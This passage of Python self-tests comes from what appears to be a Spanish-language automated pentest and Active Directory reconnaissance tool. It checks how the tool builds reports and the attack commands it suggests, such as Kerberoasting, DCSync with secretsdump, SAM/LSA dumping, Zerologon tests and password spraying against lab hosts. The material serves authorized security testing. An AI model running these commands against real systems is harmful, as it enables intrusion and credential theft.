    assert 'id="sec-fp-wmi"' in _gdoc and 'href="#sec-fp-wmi"' in _gdoc   # id estable por protocolo + en la barra
    assert "MSRPC / WMI" in _gdoc
    assert 'class="subhead"' in _gdoc and "Credenciales por defecto" in _gdoc and "Credenciales aportadas" in _gdoc
    assert 'details class="attempts"' in _gdoc            # "por defecto" (solo falló) va colapsado…
    assert "x\\alice" in _gdoc                            # …y lo que tuvo éxito ("aportadas") queda a la vista
    _gmd = build_markdown("10.0.0.5", [], {}, _grp_fprs, [], [], {}, [], None, "2026-01-01 00:00")
    assert _gmd.count("## MSRPC / WMI") == 1
    assert "### Credenciales aportadas" in _gmd           # sub-encabezado porque hay 2+ sub-bloques con contenido

    # #37: colapso de next-steps casi-duplicados en TODO el cuerpo del informe (no solo en Quick
    # Wins). Dos protocolos distintos que emiten el MISMO comando base con comentarios inline
    # distintos (p. ej. 'impacket-GetUserSPNs …' desde SMB y desde LDAP) deben renderizarlo UNA
    # sola vez en el <ul class='next'> (gana la 1ª aparición); un comando realmente distinto NO
    # se pierde. Clave de comparación: el comando SIN su '   # comentario'.
    # (severidad 'info' a propósito: así no entran en Quick Wins y el conteo aísla el CUERPO).
    _dedup_cmd = "impacket-GetUserSPNs dom/U:P -request -dc-ip 9.9.9.9"
    _dd_fprs = [
        {"proto": "smb", "title": "SMB", "ports": [445], "steps": [], "findings": [("info", "A")],
         "next": [_dedup_cmd + "   # Kerberoast desde SMB", "nxc smb 9.9.9.9 --shares   # shares"], "missing": []},
        {"proto": "ldap", "title": "LDAP", "ports": [389], "steps": [], "findings": [("info", "B")],
         "next": [_dedup_cmd + "   # Kerberoast desde LDAP"], "missing": []},
    ]
    _ddoc = build_html("10.0.0.6", [], {}, _dd_fprs, [], [], {}, [], None, "2026-01-01 00:00")
    # un único <li><code>…</code> con el comando compartido (gana la 1ª aparición: "desde SMB");
    # la 2ª (misma base, otro comentario: "desde LDAP") se colapsa.
    assert _ddoc.count("<code>" + _h(_dedup_cmd)) == 1, "el comando compartido debe salir una sola vez en el cuerpo"
    assert "Kerberoast desde SMB" in _ddoc and "Kerberoast desde LDAP" not in _ddoc
    assert _h("nxc smb 9.9.9.9 --shares") in _ddoc        # un comando distinto NO se descarta

    # _split_cmd: la nota de un next-step no viaja dentro del comando (ni al portapapeles).
    assert _split_cmd("nxc smb 1.1.1.1 --shares   # lista shares") == ("nxc smb 1.1.1.1 --shares", "lista shares")
    assert _split_cmd("nxc smb x -p 'a  # b' -k  # nota") == ("nxc smb x -p 'a  # b' -k", "nota")   # '#' entre comillas
    assert _split_cmd("curl http://x/#/admin") == ("curl http://x/#/admin", "")                     # '#' pegado
    assert _split_cmd("# en BloodHound: mira 'DCSync'") == ("", "en BloodHound: mira 'DCSync'")
    assert _split_cmd("Confirma estos subdominios como vhost real") == ("", "Confirma estos subdominios como vhost real")
    assert _split_cmd("rpcclient: 'queryuser <RID>' / brute de RIDs")[0] == ""
    assert _split_cmd("SOAPy d/u:p@h --users   # ADWS")[0] == "SOAPy d/u:p@h --users"   # herramienta con mayúsculas
    assert _split_cmd("Get-ADUser -Filter *")[0] == "Get-ADUser -Filter *"
    assert _split_cmd("impacket-mssqlclient u:p@h  ->  SELECT 1   # ver") == ("impacket-mssqlclient u:p@h", "luego: SELECT 1 — ver")
    assert _split_cmd("a x   # uno\nb y   # dos") == ("a x\nb y", "uno — dos")
    _sp_fp = [{"proto": "smb", "title": "SMB", "ports": [445], "steps": [], "missing": [],
               "findings": [("alta", "SMB: share legible")],
               "next": ["smbclient //h/s -N   # baja <todo>", "# ojo: solo lectura"],
               "_cmd_for": {"SMB: share legible": ["smbclient //h/s -N   # baja <todo>"]}}]
    _sp_h = build_html("10.0.0.6", [], {}, _sp_fp, [], [], {}, [], None, "2026-01-01 00:00")
    assert 'data-cmd="smbclient //h/s -N"' in _sp_h and "# baja" not in _sp_h          # ni en la caja ni en ⧉
    assert '<div class="cnote">baja &lt;todo&gt;</div>' in _sp_h                        # nota aparte y escapada
    assert '<li class="note">ojo: solo lectura</li>' in _sp_h                           # solo comentario: sin ⧉
    _sp_md = build_markdown("10.0.0.6", [], {}, _sp_fp, [], [], {}, [], None, "2026-01-01 00:00")
    assert "- `smbclient //h/s -N` — baja &lt;todo&gt;" in _sp_md and "\n- ojo: solo lectura" in _sp_md, _sp_md
    assert "  - `smbclient //h/s -N` — baja" in _sp_md                                  # quick win en MD

    # Quick wins y accionables son UN solo bloque: cada hallazgo crítico/alto sale una vez arriba
    # (con su comando) y otra en su protocolo — no tres.
    _m3 = build_html("10.0.0.6", [], {}, _sp_fp, [], [], {}, [], None, "2026-01-01 00:00")
    assert _m3.count("SMB: share legible") == 2 and "Hallazgos accionables" not in _m3, _m3.count("SMB: share legible")
    assert _m3.count('id="sec-qw"') == 1 and 'Quick wins <span class="ct">(1)</span>' in _m3
    _m3_cards = _actionable_cards([("alta", "A"), ("info", "I"), ("critica", "C")],
                                  [{"sev": "alta", "title": "A", "cmds": ["x"], "tip": "t", "targeted": True}])
    assert [t for t, _c in _m3_cards] == ["C", "A"] and _m3_cards[1][1]["cmds"] == ["x"], _m3_cards

    # Etiquetas: 'manual' sale de la nota y 'plantilla' de los huecos del comando. Solo lo ejecutable
    # tal cual lleva data-sug (lo único que copia «Copiar comandos») y el '$'.
    for _tpl in ("coercer coerce --listener-ip TU_IP", "impacket-rbcd -delegate-to 'EQUIPO_OBJETIVO$' x",
                 "nxc ssh h -u users.txt -p pass.txt", "certipy find -u a@d -p '<pass>'",
                 "bloodyAD … add groupMember 'X' ME", "hydra -l USER -P l.txt ssh://h"):
        assert _cmd_badges(_tpl, "") == ["plantilla"], _tpl
    for _ok in ("nxc smb 10.0.0.1 -u bob -p x --shares", "cat a > b 2>&1", "sudo tee x <<KRB5EOF",
                "hydra h http-post-form '/l:u=^USER^&p=^PASS^:F=no'", "ldapsearch -b DC=a,DC=b", "echo $USER"):
        assert _cmd_badges(_ok, "") == [], _ok
    assert _cmd_badges("x", "confirma antes; paso MANUAL") == ["manual"]
    assert _cmd_badges("x", "validar credenciales (manual)") == ["manual"]
    for _risky in ("PoC: 'a veces hace BSOD', nada fiable", "pre-auth fallida cuenta → lockout; --safe aborta",
                   "rellena USER_PAYLOAD en exploit.py", "OJO: el DC no acepta NTLM, hace falta Kerberos"):
        assert _cmd_badges("x", _risky) == ["manual"], _risky
    assert _cmd_badges("x", "USER:PASS se rellena con la credencial válida") == []
    _bd_fp = [{"proto": "smb", "title": "SMB", "ports": [445], "steps": [], "missing": [], "findings": [],
               "next": ["nxc smb h --shares   # lista", "python3 s.py h   # paso MANUAL", "coercer -l TU_IP"]}]
    _bd_h = build_html("10.0.0.6", [], {}, _bd_fp, [], [], {}, [], None, "2026-01-01 00:00")
    assert _bd_h.count('data-sug="1"') == 1 and 'data-sug="1" type="button" data-cmd="nxc smb h --shares"' in _bd_h
    assert '<li class="run"><code>nxc smb h --shares</code>' in _bd_h and "<li><code>python3 s.py h</code>" in _bd_h
    assert "kind-manual" in _bd_h and "kind-plantilla" in _bd_h
    assert "button.copy[data-sug]" in _bd_h
    _bd_md = build_markdown("10.0.0.6", [], {}, _bd_fp, [], [], {}, [], None, "2026-01-01 00:00")
    assert "- **[manual]** `python3 s.py h` — paso MANUAL" in _bd_md and "- **[plantilla]** `coercer -l TU_IP`" in _bd_md

    # Credenciales por defecto: un comando que el bloque anónimo ya lanzó (con el mismo resultado) no
    # se repite, aunque cambie el entrecomillado.
    _rep_fps = [
        {"proto": "smb", "title": "SMB", "ports": [445], "findings": [], "next": [], "missing": [],
         "steps": [{"cmd": "nxc smb h -u 'guest' -p ''", "ok": False, "output": "", "note": ""}]},
        {"proto": "creds-smb", "title": "Credenciales por defecto — SMB", "ports": [445], "findings": [],
         "next": [], "missing": [],
         "steps": [{"cmd": "nxc smb h -u guest -p ''", "ok": False, "output": "", "note": ""},
                   {"cmd": "nxc smb h -u admin -p admin", "ok": False, "output": "", "note": ""}]}]
    _rep_h = build_html("10.0.0.6", [], {}, _rep_fps, [], [], {}, [], None, "2026-01-01 00:00")
    assert _rep_h.count("-u guest -p") == 0 and "-u admin -p admin" in _rep_h, _rep_h.count("guest")
    assert "1 comando ya ejecutado arriba" in _rep_h
    assert _step_key({"cmd": "a 'b c'", "ok": True}) == _step_key({"cmd": 'a "b c"', "ok": True})

    # Barra lateral: ids estables por protocolo/puerto, todos los enlaces con destino, chips de
    # severidad dentro y sin la tira de chips antigua.
    _sb_fps = [{"proto": "web", "title": "Web <b>:80", "ports": [80], "steps": [], "next": [], "missing": [],
                "findings": [("critica", "x")]},
               {"proto": "whois", "title": "WHOIS", "ports": [], "steps": [], "next": [], "missing": [], "findings": []}]
    _sb_h = build_html("10.0.0.6", [], {}, _sb_fps, [], [], {}, [], None, "2026-01-01 00:00")
    _sb_side = _sb_h[_sb_h.index('<aside class="side"'):_sb_h.index("</aside>")]
    assert 'id="sec-fp-web-80"' in _sb_h and 'id="sec-fp-whois"' in _sb_h and 'class="toc"' not in _sb_h
    assert "Web &lt;b&gt;:80" in _sb_side and "<b>:80" not in _sb_side        # título escapado también aquí
    assert '<span class="n critica">1</span>' in _sb_side and "Sin hallazgos (1)" in _sb_side
    assert 'id="sevbar"' in _sb_side and 'id="navbtn"' in _sb_h
    for _href in re.findall(r'href="#([^"]+)"', _sb_side):
        assert f'id="{_href}"' in _sb_h, _href                                # ningún enlace roto

    # Protocolos sin hallazgos: un solo bloque «Sin hallazgos (N)», cerrado, con las secciones dentro.
    _em_fps = [{"proto": p, "title": p.upper(), "ports": [n], "steps": [], "next": [], "missing": [],
                "findings": [("info", "algo")] if p == "ssh" else []}
               for p, n in (("ftp", 21), ("ssh", 22), ("ntp", 123))]
    _em_h = build_html("10.0.0.6", [], {}, _em_fps, [], [], {}, [], None, "2026-01-01 00:00")
    _em_i = _em_h.index('id="sec-empty"')
    assert _em_h.index('id="sec-fp-ssh"') < _em_i < _em_h.index('id="sec-fp-ftp"') < _em_h.index('id="sec-fp-ntp"')
    assert '<span class="tag">FTP, NTP</span><span class="pill">2</span>' in _em_h

    # Redacción de la exposición: nivel en palabras y, aparte, la nota de postura (100 = menos expuesto).
    assert [_expo_label(b) for b in ("buena", "media", "alta", "critica")] == ["baja", "media", "alta", "crítica"]
    _ex_fp = [{"proto": "smb", "title": "SMB", "ports": [445], "steps": [], "next": [], "missing": [],
               "findings": [("critica", "x")]}]
    _ex_h = build_html("10.0.0.6", [], {}, _ex_fp, [], [], {}, [], None, "x")
    _ex_pt = _posture_score([("critica", "x")])
    _ex_sc, _ex_l = _ex_pt["score"], _expo_label(_ex_pt["band"])
    assert f"Exposición {_ex_l} · postura {_ex_sc}/100" in _ex_h and f"Postura · exposición {_ex_l}" in _ex_h
    assert f"**Exposición:** {_ex_l} · postura {_ex_sc}/100 (100 = menos expuesto)" in \
        build_markdown("10.0.0.6", [], {}, _ex_fp, [], [], {}, [], None, "x")

    # Hallazgo largo: titular + «más detalle», cortando por una pausa natural y sin perder una letra.
    _lf = ("AD: 2 cuentas de alto valor (protegidas por AdminSDHolder — miembros) <x>: a, b — son los "
           "objetivos prioritarios: " + "kerberoast primero; " * 9)
    _lh, _lr = _split_long_text(_lf)
    assert _lh.endswith("<x>: a, b") and _lr.startswith(" — son") and _lh + _lr == _lf, (_lh, _lr)
    assert _split_long_text("corto — y claro") == ("corto — y claro", "")
    assert _split_long_text("x" * 400) == ("x" * 400, "")          # sin pausa: entero
    _lc = _html_finding_card("alta", _lf)
    assert '<details class="more"><summary></summary><div> — son' in _lc and "&lt;x&gt;" in _lc and "<x>" not in _lc
    assert '<span class="ftext">' in _html_finding_card("alta", "corto")

    # JS del informe: el filtro lee textContent (innerText ignora los <details> cerrados), al imprimir
    # se despliega todo y el estado sobrevive a la recarga (sessionStorage, siempre en try).
    assert "innerText" not in HTML_JS.replace("textContent y no innerText: innerText", "") and "textContent" in HTML_JS
    assert "beforeprint" in HTML_JS and "sessionStorage" in HTML_JS and "localStorage" not in HTML_JS
    assert HTML_JS.count("const side=") == 1 and HTML_JS.count("const q=") == 1

    # El «por qué» va detrás de un botón y, en un paso fallido, solo como tooltip.
    _why_h = _html_steps_raw([{"cmd": "a", "ok": True, "output": "", "note": "motivo <ok>"},
                              {"cmd": "b", "ok": False, "output": "", "note": "motivo ko"}])
    assert '<div class="why">↳ por qué: motivo &lt;ok&gt;</div>' in _why_h and "↳ por qué: motivo ko" not in _why_h
    assert 'title="por qué: motivo ko"' in _why_h
    _why_fp = [{"proto": "smb", "title": "SMB", "ports": [445], "findings": [], "next": [], "missing": [],
                "steps": [{"cmd": "a", "ok": True, "output": "", "note": "n"}]}]
    assert 'id="whybtn"' in build_html("10.0.0.6", [], {}, _why_fp, [], [], {}, [], None, "x")
    assert 'id="whybtn"' not in build_html("10.0.0.6", [], {}, [], [], [], {}, [], None, "x")

    # _html_steps: los fallidos se pliegan SIEMPRE (haya o no éxitos); los que funcionaron quedan fuera
    _st_mix = _html_steps(
        [{"cmd": "cmd-ko", "ok": False, "output": "", "note": ""}, {"cmd": "cmd-ok", "ok": True, "output": "", "note": ""}],
        collapsible=True)
    assert "1 intento sin éxito" in _st_mix and _st_mix.index("cmd-ok") < _st_mix.index("<details") < _st_mix.index("cmd-ko")
    assert "attempts" not in _html_steps([{"cmd": "a", "ok": True, "output": "", "note": ""}], collapsible=True)
    assert "attempts" in _html_steps([{"cmd": "a", "ok": False, "output": "", "note": ""}], collapsible=True)
    assert "attempts" not in _html_steps([{"cmd": "a", "ok": False, "output": "", "note": ""}], collapsible=False)
    # #24: la salida LARGA (>_STEP_OUT_FOLD_LINES líneas) se pliega bajo <details class="out">; la
    # corta se ve inline. No destructivo: la salida completa sigue DENTRO del <details>, y el
    # comando queda SIEMPRE visible (fuera del fold). Arregla la pared de texto de la enum con
    # credencial (kind=provided, que no colapsa como bloque): reuse-ldap/reuse-smb volcaban 74/29
    # pasos enteros en pantalla.
    _s24_long = "\n".join(f"line{i}" for i in range(_STEP_OUT_FOLD_LINES + 5))   # 17 líneas
    _s24_h = _html_steps_raw([{"cmd": "nxc ldap DC --users", "ok": True, "output": _s24_long, "note": ""}])
    assert 'details class="out"' in _s24_h, _s24_h
    assert f"salida: {_STEP_OUT_FOLD_LINES + 5} líneas" in _s24_h                 # resumen con nº de líneas
    assert "line0" in _s24_h and f"line{_STEP_OUT_FOLD_LINES + 4}" in _s24_h      # completa, nada se pierde
    assert "nxc ldap DC --users" in _s24_h                                        # el comando sigue visible
    _s24_short = "\n".join(f"l{i}" for i in range(_STEP_OUT_FOLD_LINES))          # 12 = en el límite, NO pliega
    _s24_hs = _html_steps_raw([{"cmd": "id", "ok": True, "output": _s24_short, "note": ""}])
    assert 'details class="out"' not in _s24_hs and "<pre>" in _s24_hs

    # _fill_domain_placeholder: solo toca 'next' (los next-steps con el placeholder literal
    # "DOMINIO" — ver fp_kerberos/fp_msrpc), nunca 'steps' (lo que de verdad se ejecutó) ni nada
    # si no hay dominio conocido todavía.
    _dom_fprs = [{"proto": "kerberos", "title": "x", "ports": [88], "steps": [
                  {"cmd": "echo DOMINIO", "ok": True, "output": "", "note": ""}],
                  "findings": [], "next": ["GetNPUsers.py DOMINIO/ -no-pass"], "missing": []}]
    _fill_domain_placeholder(_dom_fprs, None)
    assert _dom_fprs[0]["next"] == ["GetNPUsers.py DOMINIO/ -no-pass"]          # sin dominio: no toca nada
    _fill_domain_placeholder(_dom_fprs, "nexura.htb")
    assert _dom_fprs[0]["next"] == ["GetNPUsers.py nexura.htb/ -no-pass"]       # con dominio: lo rellena
    assert _dom_fprs[0]["steps"][0]["cmd"] == "echo DOMINIO"                    # steps (ejecutados) intactos

    # L5/N1: los rellenos de placeholders también reescriben '_cmd_for' (Quick Wins): el mismo comando
    #        no sale rellenado en 'next' y con <DOMINIO>/USER/PASS/NETBIOS-DEL-DC en Quick Wins.
    _l5 = [{"proto": "kerberos", "title": "x", "ports": [88], "steps": [], "findings": [],
            "next": ["GetNPUsers.py <DOMINIO>/ -dc NETBIOS-DEL-DC"], "missing": [],
            "_cmd_for": {"hallazgo": ["GetNPUsers.py <DOMINIO>/ -dc NETBIOS-DEL-DC"]},
            "_valid_cred": ("bob", "pw")}]
    _l5[0]["next"].append("evil-winrm -i 10.0.0.1 -u USER -p PASS")
    _l5[0]["_cmd_for"]["hallazgo"].append("evil-winrm -i 10.0.0.1 -u USER -p PASS")
    _fill_domain_placeholder(_l5, "htb.local")
    _fill_netbios_placeholder(_l5, "DC01")
    _fill_cred_placeholder(_l5)
    assert _l5[0]["_cmd_for"]["hallazgo"] == ["GetNPUsers.py htb.local/ -dc DC01",
                                              "evil-winrm -i 10.0.0.1 -u bob -p pw"], _l5
    assert _l5[0]["next"] == _l5[0]["_cmd_for"]["hallazgo"], _l5

    # "<DOMINIO>" con corchetes (convención "rellena a mano" de _ad_edge_rules, p. ej. el exploit
    # de Zerologon) — un str.replace ingenuo de "DOMINIO" no sabe quitar los corchetes y deja un
    # '<htb.local>' inválido en vez de 'htb.local' (bug real reportado en vivo contra HTB Forest).
    # _fill_domain_placeholder debe limpiar AMBAS convenciones.
    _dom_fprs3 = [{"proto": "smb", "title": "x", "ports": [445], "steps": [], "findings": [],
                   "next": ["impacket-secretsdump -just-dc '<DOMINIO>/<DC$>'@10.0.0.1"], "missing": []}]
    _fill_domain_placeholder(_dom_fprs3, "htb.local")
    assert _dom_fprs3[0]["next"] == ["impacket-secretsdump -just-dc 'htb.local/<DC$>'@10.0.0.1"], _dom_fprs3

    # netbios_computer_name: el mismo nombre que un operador tendría que ir a buscar a mano
    # para sustituir el placeholder NETBIOS-DEL-DC de Zerologon — ya lo capturan rdp-ntlm-info
    # (campo propio del protocolo, formato impacket/nmap), smb-os-discovery (a veces con un
    # '\x00' colgando, quirk conocido de ese script) o nbstat (formato real de nmap). Bug real
    # visto en un run contra INLANEFREIGHT.LOCAL: el operador copió el next-step de Zerologon
    # TAL CUAL con el placeholder sin sustituir y falló con STATUS_INVALID_COMPUTER_NAME —
    # nmap YA había capturado 'ACADEMY-EA-DC01' varias fases antes.
    _rdp_svc = [{"port": 3389, "scripts": {"rdp-ntlm-info": "Target_Name: INLANEFREIGHT\n"
                                           "NetBIOS_Computer_Name: ACADEMY-EA-DC01\n"
                                           "DNS_Domain_Name: INLANEFREIGHT.LOCAL"}}]
    assert netbios_computer_name(_rdp_svc, {}) == "ACADEMY-EA-DC01"
    _nbt_svc = [{"port": 139, "scripts": {}}]
    assert netbios_computer_name(_nbt_svc, {"nbstat": "NetBIOS name: ACADEMY-EA-DC01, "
                                             "NetBIOS user: <unknown>, NetBIOS MAC: 00:50:56:8a:f7:f2"}) == "ACADEMY-EA-DC01"
    _smbos_svc = [{"port": 445, "scripts": {"smb-os-discovery":
                  "OS: Windows Server 2019\nComputer name: ACADEMY-EA-DC01\n"
                  "NetBIOS computer name: ACADEMY-EA-DC01\\x00\nDomain name: INLANEFREIGHT.LOCAL"}}]
    assert netbios_computer_name(_smbos_svc, {}) == "ACADEMY-EA-DC01"         # sin el '\x00' colgando
    assert netbios_computer_name([{"port": 80, "scripts": {}}], {}) is None   # ninguno de los 3 corrió

    # _guess_dc_host: camino feliz (netbios_computer_name SÍ devolvió algo) → 'netbios.dominio'.
    assert _guess_dc_host(_rdp_svc, {}, [], "inlanefreight.local") == \
        "academy-ea-dc01.inlanefreight.local"
    # Bug real (HTB Cicada): DC endurecido — SMB firmado sin sesión anónima, NTLM restringido —
    # deja rdp-ntlm-info/smb-os-discovery/nbstat sin devolver el nombre NetBIOS (netbios_computer_name
    # da None). El FQDN real SÍ estaba en 'domains' (discover_domains, vía LDAP rootdse
    # dnsHostName/serverName) — _guess_dc_host debe recurrir a ahí.
    _no_netbios_svc = [{"port": 445, "scripts": {}}]
    assert _guess_dc_host(_no_netbios_svc, {}, ["cicada.vl", "dc-jpq225.cicada.vl"],
                           "cicada.vl") == "dc-jpq225.cicada.vl"
    # El dominio base en sí (sin hostname propio) no cuenta como "FQDN del objetivo".
    assert _guess_dc_host(_no_netbios_svc, {}, ["cicada.vl"], "cicada.vl") is None
    # Artefacto de zona DNS de AD (DomainDnsZones.*) descartado como candidato — ver
    # _is_ad_dns_artifact; mismo bug real que 'hostname_disp' en write_reports (Sauna).
    assert _guess_dc_host(_no_netbios_svc, {},
                           ["egotistical-bank.local", "domaindnszones.egotistical-bank.local",
                            "sauna.egotistical-bank.local"],
                           "egotistical-bank.local") == "sauna.egotistical-bank.local"
    # Sin dominio AD conocido ni netbios: no hay forma de adivinar nada.
    assert _guess_dc_host([{"port": 80, "scripts": {}}], {}, ["foo.htb"], None) is None

    # netbios_workgroup / _cc_nxc(domain=): BUG real (operador, confirmado en vivo contra 3
    # objetivos reales distintos) — sin '-d' explícito, nxc cae a usar el propio HOSTNAME del
    # objetivo como domain NTLM cuando no hay AD, y una credencial LOCAL válida se rechaza con
    # STATUS_LOGON_FAILURE por ese domain equivocado; con '-d WORKGROUP' SÍ entra. Fixture =
    # texto REAL de un nbstat real (mismo formato que el operador pegó): la entrada <00> con
    # 'Flags: <group>' es el workgroup; la del propio equipo es TAMBIÉN <00> pero <unique>.
    _nbstat_real = ("NetBIOS name: DISCOVER, NetBIOS user: <unknown>, NetBIOS MAC: 08:00:27:88:57:94\n"
                    "Names:\n"
                    "  DISCOVER<00>         Flags: <unique><active>\n"
                    "  DISCOVER<03>         Flags: <unique><active>\n"
                    "  DISCOVER<20>         Flags: <unique><active>\n"
                    "  \\x01\\x02__MSBROWSE__\\x02<01>  Flags: <group><active>\n"
                    "  WORKGROUP<00>        Flags: <group><active>\n"
                    "  WORKGROUP<1d>        Flags: <unique><active>\n"
                    "  WORKGROUP<1e>        Flags: <group><active>")
    assert netbios_workgroup([{"port": 445, "scripts": {}}], {"nbstat": _nbstat_real}) == "WORKGROUP"
    assert netbios_workgroup([{"port": 80, "scripts": {}}], {}) is None   # nbstat no corrió
    # Segundo objetivo real (dc01.soupedecode.local, mismo síntoma): el workgroup NetBIOS es el
    # nombre corto del propio dominio AD, no literalmente "WORKGROUP" — misma extracción vale.
    _nbstat_dc = ("NetBIOS name: WIN-JG67MIHZH2X, NetBIOS user: <unknown>, NetBIOS MAC: 08:00:27:38:d0:92\n"
                  "Names:\n"
                  "  WIN-JG67MIHZH2X<00>  Flags: <unique><active>\n"
                  "  SOUPEDECODE<00>      Flags: <group><active>\n"
                  "  WIN-JG67MIHZH2X<20>  Flags: <unique><active>")
    assert netbios_workgroup([{"port": 445, "scripts": {}}], {"nbstat": _nbstat_dc}) == "SOUPEDECODE"

    _real_nxcbin_dom, _real_rc_dom = nxc_bin, run_capture
    _dom_cmds = []
    globals()["nxc_bin"] = lambda: "FAKE_NXC"
    globals()["run_capture"] = lambda cmd, timeout=None, **kw: (_dom_cmds.append(cmd), (0, "[-] no"))[1]
    try:
        _cc_nxc(_fp("x", "x", []), "FAKE_NXC", "smb", "10.0.0.1", [("ken", "kenken", "ken:kenken")], domain="WORKGROUP")
        _cc_nxc(_fp("x", "x", []), "FAKE_NXC", "ftp", "10.0.0.1", [("anonymous", "anonymous@palantir", "anónimo")], domain="WORKGROUP")
        _cc_nxc(_fp("x", "x", []), "FAKE_NXC", "smb", "10.0.0.1", [("ken", "kenken", "ken:kenken")])
    finally:
        globals()["nxc_bin"], globals()["run_capture"] = _real_nxcbin_dom, _real_rc_dom
    assert "-d" in _dom_cmds[0] and _dom_cmds[0][_dom_cmds[0].index("-d") + 1] == "WORKGROUP", _dom_cmds[0]
    assert "-d" not in _dom_cmds[1], _dom_cmds[1]   # ftp: sin NTLM, domain se ignora
    assert "-d" not in _dom_cmds[2], _dom_cmds[2]   # sin domain conocido: sin '-d' (comportamiento de siempre)

    # Mismo fix de domain, pero en Fase 5d (provided_creds_check y sus ayudantes _nxc_bulk/
    # _nxc_try_cred/_dump_sam_lsa) — no es el mismo código que _cc_nxc (Fase 5c), así que necesita
    # su propia cobertura: cada función abre su PROPIO proceso nxc y hay que confirmar que CADA
    # una mete '-d' cuando toca, y que --local-auth (nxc fuerza domain=hostname en ese modo, ver
    # nxc/protocols/smb.py) sigue ganando y dejando '-d' fuera.
    _real_nxcbin_dom2, _real_rc_dom2 = nxc_bin, run_capture
    _dom2_cmds = []
    globals()["nxc_bin"] = lambda: "FAKE_NXC"
    globals()["run_capture"] = lambda cmd, timeout=None, **kw: (_dom2_cmds.append(cmd), (0, "[-] no"))[1]
    try:
        _nxc_bulk(_fp("x", "x", []), "smb", "10.0.0.1", 445, 445, ["ken"], ["kenken"], False, "FAKE_NXC", False, False,
                  domain="WORKGROUP")
        _nxc_bulk(_fp("x", "x", []), "smb", "10.0.0.1", 445, 445, ["ken"], ["kenken"], False, "FAKE_NXC", False, True,
                  domain="WORKGROUP")   # local_auth=True: '-d' se ignora, nxc ya fuerza domain=hostname
    finally:
        globals()["nxc_bin"], globals()["run_capture"] = _real_nxcbin_dom2, _real_rc_dom2
    assert "-d" in _dom2_cmds[0] and _dom2_cmds[0][_dom2_cmds[0].index("-d") + 1] == "WORKGROUP", _dom2_cmds[0]
    assert "-d" not in _dom2_cmds[1] and "--local-auth" in _dom2_cmds[1], _dom2_cmds[1]

    globals()["run_capture"] = lambda cmd, timeout=None, **kw: (_dom2_cmds.append(cmd), (0, "[-] no"))[1]
    try:
        _nxc_try_cred("FAKE_NXC", "smb", "10.0.0.1", "ken", "kenken", False, False, None, None, domain="WORKGROUP")
        _nxc_try_cred("FAKE_NXC", "ftp", "10.0.0.1", "anonymous", "anonymous@palantir", False, False, None, None,
                      domain="WORKGROUP")   # ftp: sin NTLM, domain se ignora
    finally:
        globals()["run_capture"] = _real_rc_dom2
    assert "-d" in _dom2_cmds[2] and _dom2_cmds[2][_dom2_cmds[2].index("-d") + 1] == "WORKGROUP", _dom2_cmds[2]
    assert "-d" not in _dom2_cmds[3], _dom2_cmds[3]

    _sam_cmds = []
    globals()["run_capture"] = lambda cmd, timeout=None, **kw: (_sam_cmds.append(cmd), (0, ""))[1]
    try:
        _dump_sam_lsa(_fp("x", "x", []), "FAKE_NXC", "10.0.0.1", "ken", "kenken", domain="WORKGROUP")
    finally:
        globals()["run_capture"] = _real_rc_dom2
    assert _sam_cmds and all("-d" in c and c[c.index("-d") + 1] == "WORKGROUP" for c in _sam_cmds), _sam_cmds
    _sam_cmds2 = []
    globals()["run_capture"] = lambda cmd, timeout=None, **kw: (_sam_cmds2.append(cmd), (0, ""))[1]
    try:
        _dump_sam_lsa(_fp("x", "x", []), "FAKE_NXC", "10.0.0.1", "ken", "kenken", domain="WORKGROUP", local_auth=True)
    finally:
        globals()["run_capture"] = _real_rc_dom2
    assert _sam_cmds2 and all("-d" not in c and "--local-auth" in c for c in _sam_cmds2), _sam_cmds2

    # _nxc_identity_from_footprints: identidad (name/domain) desde la salida de nxc del footprint,
    # única fuente para un host sin 445/LDAP/DNS (SQL01). Dominio solo si es FQDN (workgroup no).
    _nxc_fp = [{"steps": [
        {"cmd": "nxc wmi ...", "ok": True,
         "output": "RPC  172.16.7.60  135  SQL01  [*] Windows 10 / Server 2019 Build 17763 (name:SQL01) (domain:INLANEFREIGHT.LOCAL)"}]}]
    assert _nxc_identity_from_footprints(_nxc_fp) == ("SQL01", "inlanefreight.local")
    # WORKGROUP: domain == name (sin punto) → NO es un dominio, se descarta
    _nxc_wg = [{"steps": [{"cmd": "x", "ok": True,
                "output": "SMB 10.0.0.9 445 FRONTDESK01 [*] Windows 10 (name:FRONTDESK01) (domain:FrontDesk01) (signing:False)"}]}]
    assert _nxc_identity_from_footprints(_nxc_wg) == ("FRONTDESK01", None)
    # sin salida de nxc con name/domain → (None, None)
    assert _nxc_identity_from_footprints([{"steps": [{"cmd": "x", "ok": True, "output": "nada"}]}]) == (None, None)

    # _fill_netbios_placeholder: mismo patrón que _fill_domain_placeholder, pero para
    # "NETBIOS-DEL-DC" — toca 'next', nunca 'steps', y nada si el nombre no se conoce.
    _nb_fprs = [{"proto": "smb", "title": "x", "ports": [445], "steps": [
                 {"cmd": "echo NETBIOS-DEL-DC", "ok": True, "output": "", "note": ""}],
                 "findings": [], "next": ["zerologon_tester.py NETBIOS-DEL-DC 10.0.0.1"], "missing": []}]
    _fill_netbios_placeholder(_nb_fprs, None)
    assert _nb_fprs[0]["next"] == ["zerologon_tester.py NETBIOS-DEL-DC 10.0.0.1"]   # sin nombre: no toca nada
    _fill_netbios_placeholder(_nb_fprs, "ACADEMY-EA-DC01")
    assert _nb_fprs[0]["next"] == ["zerologon_tester.py ACADEMY-EA-DC01 10.0.0.1"]  # con nombre: lo rellena
    assert _nb_fprs[0]["steps"][0]["cmd"] == "echo NETBIOS-DEL-DC"                  # steps (ejecutados) intactos

    # _impacket_suggest_bin: BUG real confirmado por un operador en Kali — el next-step de
    # GetNPUsers/GetUserSPNs sugería el nombre viejo "<Nombre>.py", pero el paquete apt
    # impacket-scripts los instala como "impacket-<Nombre>" (sin ".py"); tuvo que corregir el
    # comando a mano para que funcionara. Se mockea _bin_with_sudo_fallback (no el disco real).
    _real_bwsf = globals()["_bin_with_sudo_fallback"]
    globals()["_bin_with_sudo_fallback"] = lambda names, **kw: "impacket-GetNPUsers"
    try:
        assert _impacket_suggest_bin("GetNPUsers") == "impacket-GetNPUsers"   # instalado por apt: se usa ese
    finally:
        globals()["_bin_with_sudo_fallback"] = _real_bwsf
    globals()["_bin_with_sudo_fallback"] = lambda names, **kw: None
    try:
        assert _impacket_suggest_bin("GetUserSPNs") == "GetUserSPNs.py"   # ninguno instalado: nombre histórico
    finally:
        globals()["_bin_with_sudo_fallback"] = _real_bwsf
    # fp_kerberos: el next-step de AS-REP roast/Kerberoasting usa el nombre YA RESUELTO, no
